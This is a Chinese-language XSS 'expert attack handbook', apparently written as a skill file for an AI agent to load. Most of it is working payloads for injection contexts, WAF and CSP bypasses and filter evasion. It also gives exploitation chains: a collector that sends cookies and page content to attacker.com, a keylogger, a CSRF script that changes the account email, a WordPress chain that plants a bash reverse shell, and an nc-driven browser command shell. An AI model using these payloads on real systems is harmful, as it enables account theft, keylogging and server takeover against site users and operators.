---
name: xss-cross-site-scripting
description: >-
  XSS 手册。当用户可控内容到达 HTML、属性、JavaScript、DOM 危险点、上传点或多上下文渲染路径时使用。
---

# SKILL：跨站脚本（XSS）— 专家攻击手册

> **AI 加载指令**：本技能涵盖非显而易见的 XSS 技术、上下文相关的 payload 选择、WAF 绕过、CSP 绕过以及后渗透。假定读者已经知道 `<script>alert(1)</script>` — 本文件只覆盖基础模型通常遗漏的内容。对于真实世界 CVE 案例、HttpOnly 绕过策略、XS-Leaks 侧信道以及会话固定攻击，请加载配套文档 [SCENARIOS.md](./SCENARIOS.md)。

## 0. 相关路由

### 扩展场景

需要以下内容时也请加载 [SCENARIOS.md](./SCENARIOS.md)：
- Django 调试页 XSS（CVE-2017-12794）— 重复键错误 → 未转义异常 → XSS
- 旧版 IE 环境的 UTF-7 XSS（`+ADw-script+AD4-`）
- HttpOnly 绕过方法论 — 代理浏览器、会话骑乘、通过 XSS 发起 CSRF
- XS-Leaks 侧信道攻击 — 时间预言机、缓存探测、`performance.now()` 测量
- 通过 XSS 实施会话固定 — 在受害者登录前预设会话 ID
- 用于 CSP 受限环境的 DOM clobbering 技术

### 高级技巧

需要以下内容时也请加载 [ADVANCED_XSS_TRICKS.md](./ADVANCED_XSS_TRICKS.md)：
- mXSS / DOMPurify 绕过 — 命名空间混淆、`<noscript>` 解析差异、form/table 重构
- DOM Clobbering — 通过 `id`/`name` 劫持属性、HTMLCollection、深层属性链
- 现代框架 XSS — React `dangerouslySetInnerHTML`、Vue `v-html`、Angular `bypassSecurityTrust*`、Next.js SSR
- Trusted Types 绕过 — 滥用默认策略、非 TT 接收点、策略透传
- Service Worker XSS 持久化 — 恶意 SW 注册、fetch 拦截、补丁后仍存活
- PDF/SVG/MathML XSS 向量、多语言混合 payload、浏览器特定技巧
- XS-Leaks 与侧信道 — 时间预言机、frame 计数、缓存探测、错误事件预言机

在广泛喷洒 payload 之前，你可以先加载：

- 当你需要完整上传路径时（校验、存储、预览与分享行为），加载 [upload insecure files](../upload-insecure-files/SKILL.md)

### 上下文快速选择

| 上下文 | 首选 | 备选 |
|---|---|---|
| HTML 正文 | `<svg onload=alert(1)>` | `<img src=1 onerror=alert(1)>` |
| 带引号属性 | `" autofocus onfocus=alert(1)//` | `" onmouseover=alert(1)//` |
| JavaScript 字符串 | `'-alert(1)-'` | `'</script><svg onload=alert(1)>` |
| URL / href 接收点 | `javascript:alert(1)` | `data:text/html,<svg onload=alert(1)>` |
| `title` 之类的标签正文 | `</title><svg onload=alert(1)>` | `</textarea><svg onload=alert(1)>` |
| SVG / XML 接收点 | `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>` | XHTML 命名空间 payload |

```html
<svg onload=alert(1)>
<img src=1 onerror=alert(1)>
" autofocus onfocus=alert(1)//
'</script><svg onload=alert(1)>
javascript:alert(1)
data:text/html,<svg onload=alert(1)>
```

---

## 1. 注入上下文矩阵

选择 payload **之前**先确定上下文。上下文选错 = 白费尝试。

| 上下文 | 特征 | 突破口 | Payload |
|---|---|---|---|
| 标签外的 HTML | `<b>INPUT</b>` | `<svg onload=` | `<svg onload=alert(1)>` |
| HTML 属性值 | `value="INPUT"` | `"` 闭合属性 | `"onmouseover=alert(1)//` |
| 内联属性，无法闭合标签 | 带引号，`>` 被剥离 | 事件注入 | `"autofocus onfocus=alert(1)//` |
| 块级标签（title/script/textarea） | `<title>INPUT</title>` | 先闭合标签 | `</title><svg onload=alert(1)>` |
| href / src / data / action | 链接或表单 | 协议 | `javascript:alert(1)` |
| JS 字符串（单引号） | `var x='INPUT'` | 断开字符串 | `'-alert(1)-'` 或 `'-alert(1)//` |
| 带转义的 JS 字符串 | 反斜杠转义 | 双重转义 | `\'-alert(1)//` |
| JS 逻辑块 | if/函数内部 | 闭合 + 注入 | `'}alert(1);{'` |
| 页面任意位置的 JS | `<script>...INPUT` | 断开脚本 | `</script><svg onload=alert(1)>` |
| XML 页面（`text/xml`） | XML content-type | XML 命名空间 | `<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>` |

---

## 2. 多重回显攻击

当输入在同一页面的**多个位置**回显时 — 单个 payload 在所有点同时触发：

```html
<!-- Double reflection -->
'onload=alert(1)><svg/1='
'>alert(1)</script><script/1='
*/alert(1)</script><script>/*

<!-- Triple reflection -->
*/alert(1)">'onload="/*<svg/1='
`-alert(1)">'onload="`<svg/1='
*/</script>'>alert(1)/*<script/1='

<!-- Two separate inputs (p= and q=) -->
p=<svg/1='&q='onload=alert(1)>
```

---

## 3. 高级注入向量

### DOM 插入注入（当回显发生在 DOM 而非源码中）
输入通过 `.innerHTML`、`document.write`、jQuery `.html()` 插入：
```html
<img src=1 onerror=alert(1)>
<iframe src=javascript:alert(1)>
```
对于由 URL 控制的资源插入：
```html
data:text/html,<img src=1 onerror=alert(1)>
data:text/html,<iframe src=javascript:alert(1)>
```

### PHP_SELF 路径注入
当 URL 本身被回显到表单 `action` 中时：
```
https://target.com/page.php/"><svg onload=alert(1)>?param=val
```
注入到 `.php` 与 `?` 之间，并使用前导 `/`。

### 文件上传 XSS

**文件名注入**（当文件名被回显时）：
```
"><svg onload=alert(1)>.gif
```

**SVG 上传**（图片上传接受 SVG 时形成存储型 XSS）：
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>
```

**元数据注入**（当 EXIF 被回显时）：
```bash
exiftool -Artist='"><svg onload=alert(1)>' photo.jpeg
```

### postMessage XSS（无来源校验）
当页面使用 `window.addEventListener('message', ...)` 却没有校验 origin 时：
```html
<iframe src="TARGET_URL" onload="frames[0].postMessage('INJECTION','*')">
```

### postMessage 来源校验绕过
当确实校验了 origin，但使用 `.includes()` 或前缀匹配时：
```
http://facebook.com.ATTACKER.com/crosspwn.php?target=//victim.com/page&msg=<script>alert(1)</script>
```
攻击者控制 `facebook.com.ATTACKER.com` 子域。

### 基于 XML 的 XSS
响应为 `text/xml` 或 `application/xml`：
```html
<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>
<x:script xmlns:x="http://www.w3.org/1999/xhtml" src="//attacker.com/1.js"/>
```

### 无需闭合标签的脚本注入
当页面后面确实存在 `</script>` 标签时：
```html
<script src=data:,alert(1)>
<script src=//attacker.com/1.js>
```

---

## 4. CSP 绕过技术

### JSONP 端点绕过（白名单域存在 JSONP）
```html
<script src="https://www.google.com/complete/search?client=chrome&jsonp=alert(1);">
</script>
```

### AngularJS CDN 绕过（白名单 `ajax.googleapis.com`）
```html
<script src="https://ajax.googleapis.com/ajax/libs/angularjs/1.6.0/angular.min.js"></script>
<x ng-app ng-csp>{{constructor.constructor('alert(1)')()}}</x>
```

### Angular 表达式（服务端编码了 HTML 但 AngularJS 会求值）
当 `{{1+1}}` 在页面上求值为 `2` 时 — 典型的 CSTI 指标：
```javascript
// Angular 1.x sandbox escape:
{{constructor.constructor('alert(1)')()}}

// Angular 1.5.x:
{{x = {'y':''.constructor.prototype}; x['y'].charAt=[].join;$eval('x=alert(1)');}}
```

### base-uri 注入（CSP 未限制 base-uri）
```html
<base href="https://attacker.com/">
```
相对路径的 `<script src=...>` 会从攻击者服务器加载。

### 通过 Dangling Markup 的 DOM 型利用
当 CSP 阻止脚本但允许 `img` 时：
```html
<img src='https://attacker.com/log?
```
将后续页面内容泄露给攻击者。

---

## 5. 过滤与 WAF 绕过

### 参数名攻击（WAF 只检查值不检查名字）
当参数名被回显时（例如在 JSON 输出中）：
```
?"></script><base%20c%3D=href%3Dhttps:\mysite>
```
Payload 是**参数名**，而不是值。

### 编码链
```
%253C  → double-encoded <
%26lt; → HTML entity double-encoding
<%00h2 → null byte injection
%0d%0a → CRLF inside tag
```
测试顺序：回显 → 编码行为 → 识别过滤逻辑 → 变形。

### 标签变形（黑名单绕过）
```html
<ScRipt>  ← case variation
</script/x>  ← trailing garbage
<script  ← incomplete (relies on later >)
<%00iframe  ← null byte
<svg/onload=  ← slash instead of space
```

### 分片注入（剥离标签绕过）
过滤器会移除 `<x>...</x>`：
```
"o<x>nmouseover=alert<x>(1)//
"autof<x>ocus o<x>nfocus=alert<x>(1)//
```

### 不使用事件处理器的向量
```html
<form action=javascript:alert(1)><input type=submit>
<form><button formaction=javascript:alert(1)>click
<isindex action=javascript:alert(1) type=submit value=click>
<object data=javascript:alert(1)>
<iframe srcdoc=<svg/o&#x6Eload&equals;alert&lpar;1)&gt;>
<math><brute href=javascript:alert(1)>click
```

---

## 6. 二阶 XSS

**定义**：输入被存储（通常经过规范化/HTML 编码），随后在之后**取回**并插入 DOM 时未重新编码。

**经典触发 payload**（绕过即时 HTML 编码）：
```
&lt;svg/onload&equals;alert(1)&gt;
```
检查：个人资料字段、显示名称、论坛帖子 — 任何被存储后又在不同上下文中重新渲染的数据（例如管理面板 vs 用户侧）。

**存储型 → 管理后台上下文 XSS**：影响最大 — 用构造的用户名注册，等待管理员查看用户列表。

---

## 7. 盲 XSS 方法论

每个**不会立即回显**的参数都应测试盲 XSS：
- 联系表单、反馈字段
- User-agent / referer  
- 注册字段
- 错误日志注入

**盲 XSS 回连 payload**（远程 JS 文件方式）：
```html
"><script src=//attacker.com/bxss.js></script>
```

**最小收集器**（托管在 `bxss.js`）：
```javascript
var d = document;
var msg = 'URL: '+d.URL+'\nCOOKIE: '+d.cookie+'\nDOM:\n'+d.documentElement.innerHTML;
fetch('https://attacker.com/collect?'+encodeURIComponent(msg));
```

使用 **XSS Hunter** 或类似的盲 XSS 平台进行自动化收集。

---

## 8. XSS 利用链

### 窃取 Cookie
```javascript
fetch('//attacker.com/?c='+document.cookie)
// HttpOnly protected cookies → not stealable via JS, need CSRF or session fixation instead
```

### 键盘记录
```javascript
document.onkeypress = function(e) {
    fetch('//attacker.com/k?k='+encodeURIComponent(e.key));
}
```

### 通过 XSS 发起 CSRF（绕过 CSRF 防护，从 DOM 读取 CSRF token）
```javascript
var r = new XMLHttpRequest();
r.open('GET', '/account/settings', false);
r.send();
var token = /csrf_token['":\s]+([^'"<\s]+)/.exec(r.responseText)[1];
var f = new XMLHttpRequest();
f.open('POST', '/account/email/change', true);
f.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
f.send('email=attacker@evil.com&csrf='+token);
```

### WordPress XSS → RCE（管理员会话 + Hello Dolly 插件）：
```javascript
p = '/wp-admin/plugin-editor.php?';
q = 'file=hello.php';
s = '<?=`bash -i >& /dev/tcp/ATTACKER/4444 0>&1`;?>';
a = new XMLHttpRequest();
a.open('GET', p+q, 0); a.send();
$ = '_wpnonce=' + /nonce" value="([^"]*?)"/.exec(a.responseText)[1] +
    '&newcontent=' + encodeURIComponent(s) + '&action=update&' + q;
b = new XMLHttpRequest();
b.open('POST', p+q, 1);
b.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
b.send($);
b.onreadystatechange = function(){ if(this.readyState==4) fetch('/wp-content/plugins/hello.php'); }
```

### 浏览器远程控制（JS 命令 shell）
```javascript
// Injected into victim:
setInterval(function(){
    with(document)body.appendChild(createElement('script')).src='//ATTACKER:5855'
},100)
```
```bash
# Attacker listener:
while :; do printf "j$ "; read c; echo $c | nc -lp 5855 >/dev/null; done
```

---

## 9. 决策树

```
Test XSS entry point
├── Input reflected in response?
│   ├── YES → Identify context (HTML / JS / attr / URL)
│   │         → Select context-appropriate payload
│   │         → If blocked → check filter behavior
│   │         │   → Try encoding, case mutation, fragmentation
│   │         │   → Check if parameter NAME is reflected (WAF gap)
│   │         └── Success → escalate (cookie steal / CSRF / RCE)
│   └── NO  → Is it stored? → Inject blind XSS payload
│             Is it in DOM? → Check JS source for unsafe sinks
│                             (innerHTML, eval, document.write, location.href)
└── CSP present?
    ├── Check for JSONP endpoints on allow-listed domains
    ├── Check for AngularJS on CDN allow-list
    ├── Check for base-uri missing → <base> injection
    └── Check for unsafe-eval or unsafe-inline exceptions
```

---

## 10. XSS 测试流程（ZSEANO 方法）

1. **步骤 1** — 测试非恶意标签：`<h2>`、`<img>`、`<table>` — 它们是否原样回显？
2. **步骤 2** — 测试不完整标签：`<iframe src=//attacker.com/c=`（没有闭合的 `>`）
3. **步骤 3** — 编码探针：`<%00h2`、`%0d`、`%0a`、`%09`、`%253C`  
4. **步骤 4** — 如果过滤 `<script>` 和 `onerror`，但不拦截 `<script `（没有闭合）：`<script src=//attacker.com?c=`
5. **步骤 5** — 黑名单检查：`<svg>` 是否有效？`<ScRiPt>` 是否有效？
6. 注意：**同一个过滤器很可能也存在于其他地方** — 如果他们在搜索中过滤 `<script>`，那么在上传文件名中是否过滤？在个人简介中呢？

**关键洞察**：过滤器的存在 = 漏洞存在，开发者曾尝试修补。顺着这条线索排查整个应用。
